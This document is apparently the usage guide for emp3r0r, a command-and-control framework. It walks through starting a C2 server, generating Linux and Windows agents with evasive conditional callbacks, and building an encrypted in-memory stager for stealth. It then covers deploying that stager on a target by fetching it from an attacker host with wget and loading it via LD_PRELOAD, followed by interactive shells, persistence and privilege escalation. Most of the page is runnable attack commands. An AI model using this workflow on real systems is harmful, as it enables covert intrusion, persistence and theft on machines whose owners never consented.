# emp3r0r Workflow

This guide outlines the typical workflow for using emp3r0r, from setting up the C2 server to managing agents.

## 1. Start the C2 Server

The C2 server is the central hub for managing agents.

```bash
# Start the C2 server
emp3r0r server --c2-hosts 'your.domain.com' --port 12345 --operators 2
```

Then, in a new terminal window (or tmux pane), start the client console:

```bash
emp3r0r client --c2-port 12345 --server-wg-key 'key...' --c2-host your.domain.com
```

This will launch the console interface.

## 2. Generate an Agent (with Conditional C2)

Generate the agent from the console and enable conditional C2 so it only calls home when your indicator is online. Use a non-zero `--indicator-wait-max` or the feature stays off.

```bash
# In the emp3r0r console (validate flags in generate cmd)
generate --type linux_executable --arch amd64 \
    --indicator https://example.com/ok.txt \
    --indicator-wait-min 60 --indicator-wait-max 180
```

Key flags (see `generate -h`):

- `--type`: Payload type (`linux_executable`, `linux_so`, `windows_executable`, `windows_dll`).
- `--arch`: Target architecture (`amd64`, `386`, `arm64`, ...).
- `--indicator`: URL agents must reach before contacting C2.
- `--indicator-wait-min` / `--indicator-wait-max`: Randomized delay between indicator checks. **`--indicator-wait-max` must be > 0** to enable conditional C2.
- `--cc`, `--proxy`, `--cdn`, `--kcp`: Transport options as needed.

The generated agent is saved under `~/.emp3r0r` (default workspace).

## 3. Set up a Stager (recommended for stealth)

Use the stager to keep the full agent encrypted at rest and only decrypt in memory on the target.

1. **Host the encrypted payload**: From the console, run `use stager`, set `DOWNLOAD_HOST`, `DOWNLOAD_PORT`, `DOWNLOAD_PATH`, `DOWNLOAD_KEY`, choose `BUILD_EXE`/`ARCH`, then `run` to build the stager and place the encrypted payload on the emp3r0r listener (you can put a reverse proxy in front of it).
2. **Serve the payload**: Serve it via the emp3r0r listener (optionally behind a reverse proxy); the stager cannot download from arbitrary servers.
3. **Deploy stager to target**: Drop `stager.so` (preferred) or the executable to the target.
4. **Execute**: For `.so`, load via `LD_PRELOAD=./stager.so <benign_cmd>`; for exe, run it directly. The stager fetches, decrypts, and runs the agent in memory, then obeys the conditional C2 indicator before contacting C2.

## 4. Deploy to Target

Transfer the agent (or stager) to the target machine. You can use `scp`, `curl`, `wget`, or any other method.

### Execution

- **Stager path (recommended)**

```bash
# On target
wget http://attacker-ip:8000/stager.so
LD_PRELOAD=./stager.so ls   # or run stager executable directly
```

The stager pulls the encrypted agent, decrypts in memory, and the agent waits on your indicator before dialing C2.

- **Standalone agent**

```bash
chmod +x agent
./agent
```

## 5. Manage Agents

Once the agent runs, it will connect back to the C2 server. You will see a notification in the console.

```bash
# List connected agents
ls_targets

# Select an agent to interact with
target <agent_id>
# or
target <agent_tag>
```

## 6. Post-Exploitation

After selecting an agent, you can use various modules to perform tasks.

```bash
# List available modules
ls_modules

# Use a module
use <module_name>

# Set module options
set <option> <value>

# Run the module
run
```

### Common Tasks

- **File Management**: Use `ls`, `cd`, `cp`, `mv`, `rm`, `get`, `put` commands directly in the console.
- **Shell Access**: Use the `interactive_shell` module for a fully interactive shell.
- **Persistence**: Use the `get_persistence` module.
- **Privilege Escalation**: Use the `lpe_suggest` module.
